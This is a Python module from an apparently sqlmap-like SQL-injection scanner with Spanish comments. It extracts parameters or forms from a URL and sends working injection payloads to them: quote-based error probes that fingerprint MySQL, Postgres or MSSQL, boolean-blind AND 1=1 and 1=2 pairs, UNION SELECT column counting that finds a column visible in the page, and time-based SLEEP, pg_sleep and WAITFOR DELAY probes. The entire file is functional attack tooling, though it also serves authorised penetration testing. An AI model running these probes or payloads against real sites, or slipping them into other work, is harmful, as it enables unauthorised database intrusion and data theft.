"""Detección de inyecciones: error, boolean, union y time + elección de motor."""

import secrets

from . import engines
from . import http as http_mod


class ScannerError(Exception):
    """Problema de contrato: URL sin parámetros, página caída, etc."""


class Target(object):
    """Un punto inyectable: (url, método, lista [nombre, valor])."""

    def __init__(self, url, method, params, source_url=None):
        self.url = url
        self.method = method.upper()
        self.params = [[str(n), str(v)] for n, v in params]
        self.source_url = source_url or url

    def with_value(self, index, value):
        params = [list(p) for p in self.params]
        params[index][1] = value
        return params

    def display_url(self):
        if self.method == "GET":
            return http_mod.build_url(self.url, self.params)
        return self.url

    def describe(self):
        return {
            "url": self.display_url(),
            "method": self.method,
            "parameters": [n for n, _ in self.params],
        }


def targets_from(url, method, client):
    """Construye los Targets: parámetros GET de la URL o formulario POST."""
    method = method.upper()
    if method == "GET":
        base, params = http_mod.split_url(url)
        if params:
            return [Target(base, "GET", params, source_url=url)]
        # sin query: buscamos formularios GET en la página
        try:
            page = client.get(url)
        except http_mod.HttpError as exc:
            raise ScannerError("no se pudo cargar la URL: %s" % exc)
        for form in http_mod.parse_forms(page.text, url):
            if form["method"] == "get":
                return [Target(form["action"], "GET", form["inputs"], source_url=url)]
        raise ScannerError("la URL no tiene parámetros (?clave=valor) ni formulario GET")
    # POST: hay que encontrar el formulario en la página
    try:
        page = client.get(url)
    except http_mod.HttpError as exc:
        raise ScannerError("no se pudo cargar la página para buscar el formulario: %s" % exc)
    forms = [f for f in http_mod.parse_forms(page.text, url) if f["method"] == "post"]
    if forms:
        best = max(forms, key=lambda f: len(f["inputs"]))
        return [Target(best["action"], "POST", best["inputs"], source_url=url)]
    base, params = http_mod.split_url(url)
    if params:
        return [Target(base, "POST", params, source_url=url)]
    raise ScannerError("no se encontró ningún formulario POST en la página")


class ScanResult(object):
    def __init__(self, target):
        self.target = target
        self.injectable = False
        self.engine = None
        self.parameter = None
        self.context = None
        self.techniques = []
        self.payloads = {}
        self.union = None
        self.boolean = None

    def as_dict(self):
        return {
            "url": self.target.display_url(),
            "method": self.target.method,
            "parameter": self.parameter,
            "engine": self.engine,
            "context": self.context,
            "injectable": self.injectable,
            "techniques": list(self.techniques),
            "payloads": dict(self.payloads),
        }


# Expresiones de tiempo por motor (se meten detrás de AND ... -- -)
TIME_EXPR = {
    "mysql": "AND SLEEP(2)",
    "postgres": "AND (SELECT 1 FROM pg_sleep(2))=1",
    "mssql": "AND 1=1; WAITFOR DELAY '0:0:2'",
}

COMMENT = "-- -"


class Scanner(object):
    def __init__(self, client, verbose=False):
        self.client = client
        self.verbose = verbose

    def log(self, message):
        if self.verbose:
            print("[*] %s" % message)

    def send(self, target, params):
        return self.client.send(target.url, target.method, params)

    # ------------------------------------------------------------------ #
    def scan(self, target):
        result = ScanResult(target)
        base = self.send(target, target.params)
        for idx, (name, value) in enumerate(target.params):
            self.log("probando parámetro %r (valor original %r)" % (name, value))
            found = self._probe(target, idx, base)
            if found:
                result.injectable = True
                result.parameter = name
                result.engine = found["engine"]
                result.context = found["context"]
                result.techniques = found["techniques"]
                result.payloads = found["payloads"]
                result.union = found["union"]
                result.boolean = found["boolean"]
                break
        return result

    # ------------------------------------------------------------------ #
    def _probe(self, target, idx, base):
        original = target.params[idx][1]
        techniques = []
        payloads = {}
        engine = None
        context = None
        union_info = None
        boolean_info = None

        # 1) error-based: una comilla rompe la consulta y el motor se delata
        for quote in ("'", '"'):
            payload = original + quote
            try:
                resp = self.send(target, target.with_value(idx, payload))
            except http_mod.HttpError:
                continue
            eng = engines.detect_engine(resp.text)
            if eng:
                engine = eng
                techniques.append("error")
                payloads["error"] = payload
                self.log("error-based: motor %s con payload %r" % (engine, payload))
                break

        # 2) boolean-based blind: 1=1 vs 1=2
        boolean_info = self._boolean_probe(target, idx, base)
        if boolean_info:
            context = boolean_info["context"]
            techniques.append("boolean")
            payloads["boolean_true"] = boolean_info["true"]
            payloads["boolean_false"] = boolean_info["false"]
            self.log("boolean-based: contexto %s" % context)

        # 3) union-based: contar columnas y buscar una visible
        for ctx in ([context] if context else ["string", "numeric"]):
            info = self._union_probe(target, idx, ctx)
            if info:
                union_info = info
                if context is None:
                    context = ctx
                techniques.append("union")
                payloads["union"] = info["payload"]
                self.log("union-based: %d columnas, visible la %d"
                         % (info["columns"], info["visible"]))
                break

        # 4) time-based: confirma a ciegas y distingue motores sin error
        if context is not None:
            candidates = [engine] if engine else ["mysql", "postgres", "mssql"]
            for candidate in candidates:
                if not candidate or candidate not in TIME_EXPR:
                    continue
                if self._time_probe(target, idx, context, candidate, base):
                    if engine is None:
                        engine = candidate
                    techniques.append("time")
                    payloads["time"] = self._time_payload(original, context,
                                                          candidate)
                    self.log("time-based: motor %s" % candidate)
                    break

        if not techniques:
            return None
        return {
            "engine": engine,
            "context": context,
            "techniques": techniques,
            "payloads": payloads,
            "union": union_info,
            "boolean": boolean_info,
        }

    # ------------------------------------------------------------------ #
    def _boolean_probe(self, target, idx, base):
        original = target.params[idx][1]
        variants = (
            ("string", "' AND 1=1-- -", "' AND 1=2-- -"),
            ("string", "' AND '1'='1", "' AND '1'='2"),
            ("numeric", " AND 1=1-- -", " AND 1=2-- -"),
            ("numeric", " AND 1=1", " AND 1=2"),
        )
        for context, t_suffix, f_suffix in variants:
            t_payload = original + t_suffix
            f_payload = original + f_suffix
            try:
                r_true = self.send(target, target.with_value(idx, t_payload))
                r_false = self.send(target, target.with_value(idx, f_payload))
            except http_mod.HttpError:
                continue
            if engines.detect_engine(r_true.text) or engines.detect_engine(r_false.text):
                continue
            if http_mod.similar(r_true, base) and not http_mod.similar(r_true, r_false):
                return {
                    "context": context,
                    "true": t_payload,
                    "false": f_payload,
                    "r_true": r_true,
                    "r_false": r_false,
                }
        return None

    # ------------------------------------------------------------------ #
    def _union_prefix(self, original, context):
        return original + ("' UNION SELECT " if context == "string"
                           else " UNION SELECT ")

    def _union_probe(self, target, idx, context):
        original = target.params[idx][1]
        for columns in range(1, 13):
            payload = (self._union_prefix(original, context)
                       + ", ".join(["NULL"] * columns) + COMMENT)
            try:
                resp = self.send(target, target.with_value(idx, payload))
            except http_mod.HttpError:
                return None
            if resp.status >= 500 or engines.detect_engine(resp.text):
                continue                      # columnas incorrectas o error
            # token en minúsculas dentro de UPPER(...): si la app refleja el
            # payload tal cual (echo), se ve 'vaxtoken' pero NO 'VAXTOKEN';
            # solo el SQL ejecutado devuelve el token en mayúsculas.
            token = "vax" + secrets.token_hex(5)
            upper_token = token.upper()
            for pos in range(columns):
                cols = ["NULL"] * columns
                cols[pos] = "UPPER('%s')" % token
                try:
                    r2 = self.send(target, target.with_value(
                        idx, self._union_prefix(original, context)
                        + ", ".join(cols) + COMMENT))
                except http_mod.HttpError:
                    return None
                if upper_token in r2.text:
                    payload_ok = (self._union_prefix(original, context)
                                  + ", ".join(cols) + COMMENT)
                    return {"columns": columns, "visible": pos,
                            "payload": payload_ok}
            return None                       # UNION no reflejado: no sirve
        return None

    # ------------------------------------------------------------------ #
    def _time_payload(self, original, context, engine):
        return (original + ("' " if context == "string" else " ")
                + TIME_EXPR[engine] + " " + COMMENT)

    def _time_probe(self, target, idx, context, engine, base):
        if engine not in TIME_EXPR or context is None:
            return False
        original = target.params[idx][1]
        payload = self._time_payload(original, context, engine)
        try:
            resp = self.send(target, target.with_value(idx, payload))
        except http_mod.HttpError:
            return False
        return resp.elapsed >= 1.5 and (resp.elapsed - base.elapsed) >= 1.0
